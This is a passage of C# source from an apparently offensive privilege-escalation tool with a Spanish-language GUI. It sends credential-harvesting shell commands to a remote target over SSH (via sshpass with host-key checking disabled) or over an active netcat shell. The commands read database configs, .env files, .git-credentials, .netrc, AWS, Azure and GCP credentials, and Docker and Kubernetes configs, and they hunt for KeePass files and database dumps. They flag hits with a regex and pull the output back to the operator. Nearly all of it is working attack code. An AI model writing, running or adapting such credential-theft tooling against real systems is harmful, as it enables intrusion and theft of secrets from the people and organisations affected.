                await RunOnTarget(@"grep -rn -i 'password\|passwd\|db_pass\|secret_key\|api_key\|api_secret\|mysql_pwd' /var/www /opt /etc --include='*.php' --include='*.conf' --include='*.ini' --include='*.yml' --include='*.yaml' --include='*.xml' --include='*.cfg' --include='*.cnf' --include='*.properties' --include='*.json' --include='*.toml' 2>/dev/null | grep -v Binary | grep -v /usr/share/doc | head -50");
                AppendSection("DATABASE CONFIGS");
                await RunOnTarget("cat /etc/mysql/debian.cnf 2>/dev/null; cat /etc/mysql/my.cnf 2>/dev/null | grep -i pass; cat /etc/postgresql/*/main/pg_hba.conf 2>/dev/null; cat /etc/my.cnf 2>/dev/null | grep -i pass");
                AppendSection("TOMCAT / WILDFLY");
                await RunOnTarget("find / -name 'tomcat-users.xml' -o -name 'context.xml' 2>/dev/null | head -5; cat $(find / -name 'tomcat-users.xml' 2>/dev/null | head -1) 2>/dev/null | grep -i 'password\\|username'");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnEnvGitCreds_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando .env y .git-credentials...");
            try
            {
                AppendSection(".ENV FILES");
                await RunOnTarget("find / -maxdepth 5 -name '.env' -o -name '.env.*' 2>/dev/null | grep -v /proc | grep -v /sys | head -20");
                await RunOnTarget("for f in $(find / -maxdepth 5 -name '.env' 2>/dev/null | grep -v /proc | head -10); do echo \"=== $f ===\"; cat \"$f\" 2>/dev/null | grep -i -E 'pass|secret|key|token|database'; done");
                AppendSection(".GIT-CREDENTIALS");
                await RunOnTarget("find / -name '.git-credentials' 2>/dev/null | head -5; cat /home/*/.git-credentials /root/.git-credentials 2>/dev/null");
                AppendSection(".NETRC");
                await RunOnTarget("find / -name '.netrc' 2>/dev/null | head -5; cat /home/*/.netrc /root/.netrc 2>/dev/null");
                AppendSection("GPG KEYS");
                await RunOnTarget("find / -name '*.gpg' -o -name 'secring.*' 2>/dev/null | grep -v /proc | head -10");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnCloudCreds_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando credenciales cloud...");
            try
            {
                AppendSection("AWS CREDENTIALS");
                await RunOnTarget("cat /home/*/.aws/credentials /root/.aws/credentials 2>/dev/null; cat /home/*/.aws/config /root/.aws/config 2>/dev/null");
                await RunOnTarget("env 2>/dev/null | grep -i -E 'AWS_|AMAZON_' | head -10");
                AppendSection("AZURE");
                await RunOnTarget("find / -name 'accessTokens.json' -o -name 'azureProfile.json' -o -name 'TokenCache.dat' 2>/dev/null | head -5");
                await RunOnTarget("env 2>/dev/null | grep -i 'AZURE_' | head -10");
                AppendSection("GCP");
                await RunOnTarget("find / -path '*/.config/gcloud/*' -name '*.json' 2>/dev/null | head -5");
                await RunOnTarget("env 2>/dev/null | grep -i -E 'GOOGLE_|GCLOUD_' | head -10");
                AppendSection("DOCKER CONFIG");
                await RunOnTarget("cat /home/*/.docker/config.json /root/.docker/config.json 2>/dev/null | grep -v '^$' | head -20");
                AppendSection("KUBERNETES");
                await RunOnTarget("cat /home/*/.kube/config /root/.kube/config 2>/dev/null | grep -i -E 'token|password|certificate-authority' | head -10");
                await RunOnTarget("find / -name 'kubeconfig' -o -name '.kubeconfig' 2>/dev/null | grep -v /proc | head -5");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnBackupDumps_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando backups y DB dumps...");
            try
            {
                AppendSection("SQL DUMPS");
                await RunOnTarget("find / -type f \\( -name '*.sql' -o -name '*.sql.gz' -o -name '*.sql.bak' -o -name '*.sql.zip' -o -name '*.dump' -o -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' \\) 2>/dev/null | grep -v /proc | grep -v /sys | head -25");
                AppendSection("BACKUP FILES");
                await RunOnTarget("find / -type f \\( -name '*.bak' -o -name '*.old' -o -name '*.backup' -o -name '*.orig' -o -name '*.save' -o -name '*.swp' -o -name '*~' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share | head -25");
                AppendSection("COMPRESSED ARCHIVES");
                await RunOnTarget("find / -type f \\( -name '*.tar.gz' -o -name '*.tgz' -o -name '*.zip' -o -name '*.7z' -o -name '*.rar' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share | head -25");
                AppendSection("KEEPASS / PASSWORD MANAGERS");
                await RunOnTarget("find / -type f \\( -name '*.kdbx' -o -name '*.kdb' -o -name '*.psafe3' -o -name '*.1pif' \\) 2>/dev/null | grep -v /proc | head -10");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SEARCHSPLOIT MANUAL (runs locally) ───────────────────────
        private async void BtnSploitManual_Click(object sender, RoutedEventArgs e)
        {
            var q = TxtSploitQuery.Text.Trim();
            if (string.IsNullOrEmpty(q)) { AppendOut("[!] Escribe un término de búsqueda.\n"); return; }
            Start($"searchsploit (local) {q}");
            try { await RunLocally($"searchsploit {q} 2>&1"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── Execution helpers ─────────────────────────────────────────

        // Runs cmd on target — via SSH or via active NC session
        private async Task RunOnTarget(string cmd)
        {
            if (NcMode)
            {
                var proc = MainWindow.Instance.ActiveShellProcess;
                if (proc == null) { AppendOut("[!] No hay sesión NC activa\n"); return; }

                var preview = cmd.Split('\n')[0].Length > 80 ? cmd.Split('\n')[0][..80] + "…" : cmd.Split('\n')[0];
                AppendOut($"[→ NC shell] {preview}\n");

                var marker = $"__PE_{DateTime.UtcNow.Ticks}__";
                var tcs    = new TaskCompletionSource();
                var ct     = _cts?.Token ?? CancellationToken.None;

                var prevTap = MainWindow.Instance.ShellOutputTap;
                MainWindow.Instance.ShellOutputTap = line =>
                {
                    prevTap?.Invoke(line);
                    if (line.Contains(marker) || ct.IsCancellationRequested)
                        tcs.TrySetResult();
                };

                MainWindow.Instance.SendToActiveShell($"{cmd}; echo '{marker}'");

                await Task.WhenAny(tcs.Task, Task.Delay(30_000));
                MainWindow.Instance.ShellOutputTap = prevTap;

                if (ct.IsCancellationRequested)
                    throw new OperationCanceledException(ct);
            }
            else
            {
                var sshCmd  = BuildSshCmd(cmd);
                var preview = cmd.Split('\n')[0].Length > 80 ? cmd.Split('\n')[0][..80] + "…" : cmd.Split('\n')[0];
                AppendOut($"[→ {SshUser}@{SshHost}] {preview}\n");
                await App.Tools.RunAsync(sshCmd, AppendLine, _cts!.Token);
            }
        }

        // Runs cmd on target and returns captured stdout
        private async Task<string> RunOnTargetCapture(string cmd)
        {
            if (NcMode)
            {
                var proc = MainWindow.Instance.ActiveShellProcess;
                if (proc == null) return "";

                var sb     = new StringBuilder();
                var marker = $"__PE_CAP_{DateTime.UtcNow.Ticks}__";
                var tcs    = new TaskCompletionSource();
                var ct     = _cts?.Token ?? CancellationToken.None;

                var prevTap = MainWindow.Instance.ShellOutputTap;
                MainWindow.Instance.ShellOutputTap = line =>
                {
                    prevTap?.Invoke(line);
                    if (line.Contains(marker))
                        tcs.TrySetResult();
                    else
                        sb.AppendLine(line);
                    if (ct.IsCancellationRequested)
                        tcs.TrySetResult();
                };

                MainWindow.Instance.SendToActiveShell($"{cmd}; echo '{marker}'");

                await Task.WhenAny(tcs.Task, Task.Delay(8_000));
                MainWindow.Instance.ShellOutputTap = prevTap;

                return sb.ToString();
            }
            else
            {
                // Use App.Tools.RunAsync (same execution path as RunOnTarget) to inherit SSH agent
                var sb = new StringBuilder();
                var ct = _cts?.Token ?? CancellationToken.None;
                await App.Tools.RunAsync(BuildSshCmd(cmd), line => sb.AppendLine(line), ct);
                return sb.ToString();
            }
        }

        // Runs cmd locally in WSL (searchsploit etc.)
        private async Task RunLocally(string cmd)
        {
            AppendOut($"[LOCAL] {cmd}\n");
            await App.Tools.RunAsync(cmd, AppendLine, _cts!.Token);
        }

        private string BuildSshCmd(string cmd)
        {
            var escaped = cmd.Replace("'", "'\\''");
            if (!string.IsNullOrEmpty(SshPass))
            {
                var passEscaped = SshPass.Replace("'", "'\\''");
                return $"sshpass -p '{passEscaped}' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=10 -p {SshPort} {SshUser}@{SshHost} '{escaped}' 2>&1";
            }
            // BatchMode=yes: fail immediately instead of prompting (key-based auth)
            return $"ssh -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=10 -p {SshPort} {SshUser}@{SshHost} '{escaped}' 2>&1";
        }

        private bool ValidateSsh()
        {
            if (!HasSsh)
            {
                AppendOut("[!] Introduce el host SSH del target primero.\n");
                SetStatus("Falta host SSH");
                return false;
            }
            return true;
        }

        // ── UI helpers ────────────────────────────────────────────────
        private void Start(string msg)
        {
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            TxtOutput.Text = "";
            SetStatus(msg);
            AppendOut($"[*] {msg}\n");
        }

        private void Done()
        {
            SetStatus("Done");
            AppendOut("\n[+] Completado.");
        }

        private void AppendSection(string title)
        {
            var line = new string('═', 50);
            TxtOutput.Text += $"\n{line}\n  {title}\n{line}\n";
            TxtOutput.ScrollToEnd();
        }

        private void SetStatus(string s) => TxtStatus.Text = s;

        private void AppendLine(string l)
        {
            Dispatcher.BeginInvoke(() =>
            {
                var line = l;
                if (Regex.IsMatch(l, @"VULNERABLE|CVE-\d|exploit|NOPASSWD|uid=0\(root\)|root.*uid=0|\bpassword\s*[:=]|\bsecret\s*[:=]", RegexOptions.IgnoreCase))
                {
                    _findings++;
                    line = $"[!!!] HALLAZGO → {l}";
                    TxtFindings.Text = $"⚠ {_findings} hallazgos";
                }
                TxtOutput.Text += line + "\n";
                TxtOutput.ScrollToEnd();
            });
        }

        private void AppendOut(string l) { TxtOutput.Text += l; TxtOutput.ScrollToEnd(); }

        private void BtnStop_Click(object sender, RoutedEventArgs e) { _cts?.Cancel(); SetStatus("Cancelado"); }
        private void BtnClear_Click(object sender, RoutedEventArgs e) { TxtOutput.Text = ""; _findings = 0; TxtFindings.Text = ""; SetStatus("Ready"); }

        private void BtnSave_Click(object sender, RoutedEventArgs e)
        {
            var dlg = new Microsoft.Win32.SaveFileDialog
            {
                Filter = "Text files (*.txt)|*.txt",
                FileName = $"privesc_{App.Config.Target}_{DateTime.Now:yyyyMMdd_HHmm}.txt"
            };
            if (dlg.ShowDialog() == true) File.WriteAllText(dlg.FileName, TxtOutput.Text);
        }
    }

    internal static class PrivEscExtensions
    {
        public static string IfEmpty2(this string s, string fallback) =>
            string.IsNullOrWhiteSpace(s) ? fallback : s;
    }
}
